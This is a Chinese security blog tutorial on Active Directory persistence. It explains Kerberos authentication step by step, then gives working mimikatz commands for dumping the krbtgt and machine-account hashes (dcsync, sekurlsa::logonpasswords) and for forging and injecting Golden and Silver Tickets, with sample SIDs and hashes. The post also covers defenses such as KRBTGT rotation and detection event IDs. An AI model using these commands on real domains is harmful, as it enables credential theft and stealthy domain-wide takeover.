原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247489994&idx=1&sn=61168d78a146748cebc9bf7ac95974e4&chksm=c018d3c2f76f5ad4c5d5a1a69847968097bb9013813d7e13c92301af9323a45c02b4453b2744

# 11 域渗透权限维持：黄金票据与白银票据，从 Kerberos 原理到伪造复现

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-25 00:00

![封面图](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_01.jpg)


域环境里最值钱的东西，不是某台机器的管理员权限，而是 Kerberos 协议本身。这套认证机制在 BlackHat 2014 上被 Alva Duckwall 和 Benjamin Delpy（@gentilkiwi）公开演示过——演讲指出的不是某个补丁没打，而是协议实现层面的设计逻辑缺陷：票据是「自证」的，谁掌握了对的密钥，谁就能造出一张真的票。这也意味着，Windows 里所有使用 Kerberos 的场景，都存在这类攻击面。

所以这篇不从工具讲起，从协议讲起：先把 Client、AS、TGS、SS 四个角色和六步认证流程拆开，看清楚两次票据交换到底交换了什么；搞懂之后，黄金票据（伪造 TGT）和白银票据（伪造 ST）为什么能成立，就是一目了然的事。后半段是实操，两种票据的信息收集、伪造命令和完整步骤都写全了。

两者的门槛差得很远：黄金票据需要拿到域控、拿到 krbtgt 的 Hash，一张票通吃全域所有机器的所有服务；白银票据只要目标机器上某个服务账号的 Hash，票只对那台机器的那个服务有效，但胜在不经过 KDC、更隐蔽。先看原理，再看怎么选。

## 一、Kerberos 协议：角色与整体流程

Kerberos 是 Windows 域认证最常用的协议，也是黄金票据和白银票据的舞台。整体流程大致如下：

![Kerberos 认证整体流程](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_02.png)

参与的角色有四个：

• **Client**：Application Client，应用客户端

• **AS**：Authentication Server，用来认证用户身份

• **TGS**：Ticket-Granting Service，用来授权服务访问

• **SS**：Service Server，用户所请求的服务

![Kerberos 四个角色](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_03.png)

完整过程可以压成六步：

1. Client 向 KDC 发起 `AS_REQ`，内容是用 Client 密码 Hash 加密的时间戳、ClientID、网络地址、加密类型等

2. KDC 用 Client 的 Hash 解密，并在 `ntds.dit`（只有域控才有的数据库）中查找该账户；核对正确就返回用 krbtgt NTLM Hash 加密的 **TGT**。TGT 里包含 PAC（Privilege Attribute Certificate）——不同账号有不同权限，PAC 就是用来区分权限的，里面有 Client 的 SID 和所在组

3. Client 凭借 TGT 向 KDC 发起针对特定服务的 `TGS_REQ`

4. KDC 用 krbtgt NTLM Hash 解密，正确就返回用服务 NTLM Hash 加密的 **TGS 票据**，并带上 PAC。注意这一步**不管用户有没有访问该服务的权限**，只要 TGT 正确，就返回 TGS 票据

5. Client 拿着 KDC 给的 TGS 票据去请求服务

6. 服务端用自己的 NTLM Hash 解密 TGS；解密正确，就拿着 PAC 去 KDC 问 Client 有没有访问权限——域控解密 PAC，取出 Client 的 SID 和所在组，再依据该服务的 ACL 判断是否放行

![image-20261124010705426](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_04.png)

打个比方：你想坐飞机，机场说必须有机票（TGT）才能登机；你去购票处（AS）出示身份证（Client name）买到机票（TGT）；拿机票登机，在检票处（TGS）出示机票，服务人员告诉你座位号（Ticket），然后你就可以坐到自己的位置上。

## 二、认证第一步：用户登录与 AS 交互

**1. 用户登录。** 用户输入用户名和密码；客户端侧，用户输入的密码经过单向 Hash 函数，生成一个 **Client 密钥**。

![用户登录生成 Client 密钥](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_05.png)

**2. 客户端向 AS 发送认证请求。** 客户端为执行登录操作的用户向 AS 发起认证请求，请求中带用户名信息，用户名以明文发送。

![客户端向 AS 发送认证请求](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_06.png)

注意：Client 向 AS 发请求时**并未发送密码或密钥信息**。

**3. AS 确认登录者身份。** AS 收到请求后，根据用户名从数据库查找是否存在；若存在，对应密码也能取到。AS 用相同的单向 Hash 函数为密码生成一个密钥——如果第 1 步用户提供的密码正确，这个密钥就和前面生成的 Client 密钥相同。

![AS 核对用户身份](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_07.png)

AS 向 Client 响应两条消息：

• **Msg A**：使用 Client 密钥加密的 Client/TGS Session Key

• **Msg B**：使用 TGS 密钥加密的 TGT，Client 无法解析

TGT 中包含如下信息：

```
Client/TGS SessionKey
Client ID
Ticket 有效时间
Client 网络地址
```

Client 收到后，用自己的 Client 密钥可以解密 Msg A，拿到 Client/TGS Session Key；但 Msg B 是用 TGS 密钥加密的，Client 解不开。

这里有三个细节值得记住：

• AS 响应的消息里，一条属于 Client，另一条属于 TGS

• Client/TGS Session Key 出现了两个拷贝，一个给 Client 端，一个给 TGS 端

• 本文提到的加密，如无特殊说明，都是对称加密

## 三、认证第二步：TGS 授权与服务访问

**1. 客户端向 TGS 发送授权请求。** 请求包含两条消息：

• **Msg C**：要请求的服务 ID（Service ID），以及上一步 AS 提供的 TGT

• **Msg D**：使用 Client/TGS Session Key 加密的 Authenticator 1，内容为 `{Client ID, Timestamp}`

![客户端向 TGS 发起授权请求](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_08.png)

**2. TGS 响应服务授权票据。** TGS 返回两条消息：

• **Msg E**：使用 Service 密钥加密的 Client-To-Server Ticket，票据里包含以下信息：

```
Client/Server SessionKey
Client 网络地址
Ticket 有效时间
Client ID
```

• **Msg F**：使用 Client/TGS Session Key 加密的 Client/Server Session Key

![TGS 返回服务授权票据](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_09.png)

Msg F 用 Client/TGS Session Key 加密，因此对 Client 可见，Client 解密后即可拿到 Client/Server Session Key；Msg E 用 Service 密钥加密，可以视作 TGS 给 Service Server 的消息，只是由 Client 一并携带过去。

**3. Client 向 SS 发送服务请求。** 消息包括：

• **Msg E**：即上一步 TGS 响应中的那条，可以理解为由 Client 替 SS 携带的消息

• **Msg G**：由 Client/Server Session Key 加密的 Authenticator 2，包含 `{Client ID, Timestamp}`，区别于前面的 Authenticator 1

![Client 向服务端发送请求](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_10.png)

为什么要多加密一层 Authenticator 2？因为 Client/Server Session Key 并没有直接明文传输，而是包在用 Service 密钥加密的 Msg E 里——Client 需要向 SS 证明自己手里确实有正确的 Client/Server Session Key，所以用它加密 Authenticator 2。

**4. SS 响应 Client。** SS 收到请求后，先用自身的 Service 密钥解密 Msg E，提取出 Client-To-Server Ticket（内含 Client/Server Session Key 和 Client ID）；再用 Client/Server Session Key 解密 Msg G，提取 Client ID，与 Ticket 中的 Client ID 比对——匹配就说明 Client 确实拥有正确的 Session Key。

![SS 验证并响应 Client](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_11.png)

随后 SS 响应 Msg H（用 Client/Server Session Key 加密的 Timestamp），Client 解密取出 Timestamp，确认与 Authenticator 2 里发出去的一致。到这一步，Client 与 SS 之间的「双向认证」就完成了。

## 四、小结：两次票据交换，对应两种伪造

整个认证可以概括成三句话：

• Client 上的用户请求 KDC 上的 AS 服务，拿到 TGT

• Client 使用 TGT 请求 KDC 上的 TGS，拿到 ST（TGS Ticket）

• Client 使用 ST 访问 Server

每一步用的加密钥匙也别混：

• Client 向 AS 发请求，用的是**用户对应的 Hash** 加密

• AS 返回两段：第一段是用**用户密钥**加密的 Client/TGS Session Key，第二段是用 **TGS 密钥**加密的 TGT

• Client 向 TGS 发两段：第一段主体是 **TGT**，第二段是用 **Client/TGS Session Key** 加密的 Authenticator 1

• TGS 返回两段：第一段是用 **Service 密钥**加密的 Client-To-Server Ticket，第二段是用 **Client/TGS Session Key** 加密的 Client/Server Session Key

• Client 向 Service Server 发两段：第一段是未解密的 **Client-To-Server Ticket**，第二段是用 **Client/Server Session Key** 加密的 Authenticator 2

• 验证通过后，Service Server 返回用 **Client/Server Session Key** 加密的 Timestamp

而整个流程里的那两张票——**Ticket-Granting-Ticket（TGT）** 和 **Client-To-Server Ticket（ST）**，就是我们说的黄金票据（Golden Ticket）和白银票据（Silver Ticket）。

最后补一个关键角色：上面反复提到的「TGS 密钥」，来源于 AD 上的一个特殊账户——它是 KDC 的服务账户，密码由系统自动分配，AD 安装时自动创建，账户名为 **krbtgt**；该账户默认禁用，不能用于交互式登录到域，也无法重命名。**谁能拿到它的 Hash，谁就能自己签发 TGT。**

## 五、黄金票据（Golden Ticket）

**原理：** 黄金票据就是伪造 krbtgt 用户的 TGT。krbtgt 是域控中负责发放票据的账户，拥有了它的权限，就可以伪造系统中的任意用户。

**利用前提：**

• 拿到域控（没错，就是拿到域控），适合做权限维持

• 有 krbtgt 用户的 Hash 值（aes hash、ntlm hash 都可以，后面指定算法即可）

**条件要求：**

• 域名

• 域的 SID 值

• 域的 KRBTGT 账户 NTLM 密码哈希

• 伪造的用户名

**第一步：获取信息。**

```
# 获取域名
whoami
net time /domain
ipconfig /all

# 获取 SID
whoami /all

# 获取 KRBTGT 账户的 NTLM 哈希或 aes-256 值（用 mimikatz）
lsadump::dcsync /domain:zz.com /user:krbtgt /csv

# 查看可伪造的管理员用户名
net group "domain admins"
```

**第二步：伪造 TGT。** 先清除所有票据，再用 mimikatz 伪造指定用户的票据并注入内存：

```
klist purge
kerberos::golden /admin:administrator /domain:zz.com /sid:S-1-5-21-1373374443-4003574425-2823219550 /krbtgt:9f3af6256e86408cb31169871fb36e60 /ptt
```

**防御要点：**

• **限制域管理员登录范围**——不要让它登录域控和少数管理服务器以外的机器，其他权限委派给自定义管理员组。这样攻击者很难摸到域控上的 `ntds.dit`；拿不到 AD 数据库，也就拿不到 KRBTGT 账户密码

• **禁用 KRBTGT 账户**，并保存当前密码和以前的密码。KRBTGT 密码哈希用于在 Kerberos 票据上签署 PAC、并对 TGT 加密；若签名和加密用了不同密钥，DC（KDC）会通过校验 KRBTGT 的历史密码来验证

• **定期更改 KRBTGT 密码**（它本质上是个管理员账户）。改一次、做 AD 备份，12 到 24 小时后再改一次，对系统环境基本无影响——这是保证 KRBTGT 密码至少每年更换一次的标准做法

• **一旦怀疑哈希泄露，立刻连改两次 KRBTGT 密码**。这会让所有现存黄金票据（以及所有活动 Kerberos 票据）立即失效，攻击者手里的 krbtgt 也就造不出有效金票了

## 六、白银票据（Silver Ticket）

**原理：** 黄金票据伪造的是 TGT（门票发放票），白银票据伪造的是 ST（门票本身）。好处是整个流程不经过 KDC，更隐蔽；代价是伪造的票据只对部分服务起作用，比如 CIFS（文件共享）、MSSQL、WinRM（Windows 远程管理）、DNS 等。

**利用前提：** 拿到目标机器的 Hash（是目标机，不一定是域控）。

**条件要求：**

• 域名

• 域 SID

• 目标服务器 FQDN

• 可利用的服务

• 服务账号的 NTLM Hash

• 需要伪造的用户名

常见可用的服务类型：

![白银票据常用服务列表](11_域渗透权限维持：黄金票据与白银票据，从_Kerberos_原理到伪造复现_img_12.png)

**第一步：信息收集。**

```
# 1、获取域名
whoami
net time /domain
ipconfig /all

# 2、获取 SID
whoami /all

# 3、目标机器的 FQDN（hostname + 域名）
net time /domain
# /target:\\WIN-75NA0949GFB.NOONE.com

# 4、可利用的服务（CIFS 是磁盘共享服务）
# /service:CIFS

# 5、要伪造的用户名
# /user:Administrator

# 6、服务账号的 NTLM Hash
# （Primary Username 是 WIN-75NA0949GFB$ 带 $ 的那个 hash，不是 admin 的）
# /rc4:08d93ddf15a6309a46daaa7ec8565296
```

注意：**服务账号就是「域控名$」**。需要利用文件共享服务 CIFS 时，就是在 14068 的基础上用 mimikatz 抓服务账号的 NTLM Hash：

```
mimikatz.exe privilege::debug sekurlsa::logonpasswords exit >> 2.txt
# 会生成 mimikatz.log 文件（在域控主机执行）
```

**第二步：伪造 ST。** 同样先清票据，再伪造并注入：

```
klist purge
kerberos::golden /domain:域名 /sid:填sid /target:完整的域控名 /service:cifs /rc4:服务账号NTLM哈希 /user:用户名 /ptt
```

## 七、票据伪造的检测思路

两种票据都会留日志，区别在留到哪儿：

• **Golden Ticket** 会在**域控**留下日志——因为它要和 KDC 交互

• **Silver Ticket** 只在**目标系统**留下日志——因为它压根不经过 KDC

所以排查时，域控侧看金票、目标主机侧看银票，两边都不能只盯一处。具体重点关注这几类事件：

• **4624**：账户登录

• **4634**：账户注销

• **4672**：管理员登录

• 以及**域字段为空**这类异常——伪造票据常常在这里露马脚

## 写在最后

把两张票放在一起对比，区别就很清楚了：

• **黄金票据**：直接抓取域控中 krbtgt 账号的 Hash，在 Client 端生成 TGT 票据——这张票对所有机器的所有服务都有效

• **白银票据**：在抓到服务 Hash 的前提下，以普通域用户的身份在 Client 端生成 TGS 票据——只针对某台机器的某个服务，只能访问指定 target 上的指定服务

它们的共同点在于：都是利用 Kerberos「票据自证」的设计——票不需要回源验证，谁有密钥谁就能签。这也解释了为什么这两种攻击从 2014 年被提出到现在，十几年了还是域渗透的必修课：打补丁堵不住它，只能靠密钥管理和日志监控去兜。

落到实操上，判断标准很简单：手上有域控、有 krbtgt，就用黄金票据，一张通吃；只拿到某台机器的服务账号 Hash，就用白银票据，安静、隐蔽、够用。而不管用哪种，**关键都不是票据怎么造，而是 krbtgt 和服务账号的 Hash 是怎么到你手上的**——前面那条链子才是真正的功夫所在。
